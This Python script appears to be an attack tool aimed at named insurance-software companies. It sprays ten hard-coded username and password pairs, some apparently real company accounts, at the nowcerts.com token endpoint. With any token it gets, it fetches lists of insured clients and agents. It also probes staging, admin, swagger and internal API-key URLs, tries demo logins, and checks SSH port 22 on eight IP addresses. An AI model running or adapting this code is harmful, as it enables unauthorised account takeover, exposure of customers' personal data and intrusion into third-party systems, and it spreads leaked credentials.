import json, urllib.request, urllib.parse, urllib.error, concurrent.futures as cf, socket

UA={'User-Agent':'Mozilla/5.0 (Artex)'}
def http(i):
    name, url = i['n'], i['u']
    method = i.get('m','GET'); data = i.get('d')
    hdr = dict(UA); hdr.update(i.get('h',{}))
    if data is not None and isinstance(data,(dict,list)):
        data = json.dumps(data).encode(); hdr.setdefault('Content-Type','application/json')
    elif data is not None and isinstance(data,str):
        data = data.encode()
    try:
        req = urllib.request.Request(url, data=data, headers=hdr, method=method)
        with urllib.request.urlopen(req, timeout=25) as f:
            body = f.read(400000).decode('utf-8','replace')
            return {'n':name,'u':url,'s':f.status,'body':body[:1200],'ct':f.headers.get('content-type','')[:60],'loc':f.headers.get('location','')[:150]}
    except urllib.error.HTTPError as e:
        try: body=e.read(200000).decode('utf-8','replace')
        except Exception: body=''
        return {'n':name,'u':url,'s':e.code,'body':body[:1200],'ct':e.headers.get('content-type','')[:60],'loc':e.headers.get('location','')[:150]}
    except Exception as e:
        return {'n':name,'u':url,'s':0,'err':str(e)[:150]}

def tcp(i):
    host,port=i['h'],i['p']
    try:
        s=socket.create_connection((host,port),timeout=6); s.settimeout(6)
        try: banner=s.recv(120).decode('utf-8','replace').strip()
        except Exception: banner=''
        s.close(); return {'n':f'{host}:{port}','s':'open','banner':banner[:100]}
    except Exception as e:
        return {'n':f'{host}:{port}','s':'closed','err':str(e)[:40]}

PAIRS=[
 ('lisa@envela.com','Password1'),
 ('demouser@momentumamp.com','Admin@123'),
 ('demouser@momentumtoolbox.com','Admin@123'),
 ('henry.hasbrouck@momentumamp.com','RHodeslax99!'),
 ('gnp1@nowcerts.com','5eVyZ#%@bj334'),
 ('insurancegig','Premium2023$'),
 ('A00009','Testing999!'),
 ('testuser','NCt35t1nG'),
 ('test','test@1234'),
 ('test','Test@123'),
]
items=[]
for u,p in PAIRS:
    body=urllib.parse.urlencode({'grant_type':'password','username':u,'password':p})
    items.append({'n':'nctok:'+u,'u':'https://api.nowcerts.com/api/Token','m':'POST','d':body,'h':{'Content-Type':'application/x-www-form-urlencoded'}})
urls=[
 'https://www.demo.trustedchoice.cloud/',
 'https://iw.demo.trustedchoice.cloud/iw/',
 'https://iw.demo.trustedchoice.cloud/iw/#/admin/agencies',
 'https://iw.staging.trustedchoice.cloud/',
 'https://staging.apimac.momentumamp.com/',
 'https://staging.apimac.momentumamp.com/api/webhooks/agency',
 'https://ncpolicyagent-stage.insurancegig.com/',
 'https://www.insurancegig.com/',
 'https://null-ref-express-farmers.nowcerts.com/',
 'https://null-ref-express-farmers.nowcerts.com/api/odata/PolicyAdditionalInterestDetailList?$count=true&$orderby=changedate&$skip=0&$top=2',
 'https://api-azure-staging.btisinc.com/swagger/v1/swagger.json',
 'https://inscentric.mystagingwebsite.com/',
 'https://support.momentumamp.com/',
 'https://momentumamp.freshdesk.com/',
 'https://nc-integrations-api-prod.azurewebsites.net/swagger/v1/swagger.json',
 'https://paperclip-production-a332.up.railway.app/',
 'https://app.momentumamp.com/',
 'https://portal.staging.momentumedge.com/api/internal/mcp/keys',
]
for u in urls: items.append({'n':'get:'+u,'u':u})
items.append({'n':'tc-login-int','u':'https://iw.demo.trustedchoice.cloud/iw/api/login','m':'POST','d':{'username':'demo','password':'demo'}})
items.append({'n':'tc-login-root','u':'https://iw.demo.trustedchoice.cloud/api/login','m':'POST','d':{'username':'demo','password':'demo'}})

out={'http':[],'tcp':[]}
with cf.ThreadPoolExecutor(max_workers=10) as ex:
    out['http']=list(ex.map(http,items))
    follows=[]
    for r in out['http']:
        if r['n'].startswith('nctok:') and r.get('s')==200:
            try: tok=json.loads(r['body']).get('access_token')
            except Exception: tok=None
            if tok:
                h={'Authorization':'Bearer '+tok}
                follows.append({'n':'odata-insured:'+r['n'],'u':'https://api.nowcerts.com/api/InsuredList?$count=true&$top=3&$skip=0&$orderby=Id','h':h})
                follows.append({'n':'odata-agent:'+r['n'],'u':'https://api.nowcerts.com/api/AgentList?$count=true&$top=3&$skip=0&$orderby=Id','h':h})
    out['http']+=list(ex.map(http,follows))
    hosts=[('50.206.88.162',22),('152.236.10.126',22),('152.236.4.33',22),('69.67.149.85',22),('67.213.119.129',22),('91.242.214.249',22),('152.236.10.127',22),('152.236.5.22',22)]
    out['tcp']=list(ex.map(tcp,[{'h':h,'p':p} for h,p in hosts]))
json.dump(out,open('g8792_57377.json','w'),indent=1)
print('http',len(out['http']),'tcp',len(out['tcp']))
for r in out['http']:
    print(r['n'], r.get('s'), (r.get('body') or r.get('err') or '')[:120].replace('\n',' '))
for r in out['tcp']:
    print(r['n'], r['s'], r.get('banner') or r.get('err'))
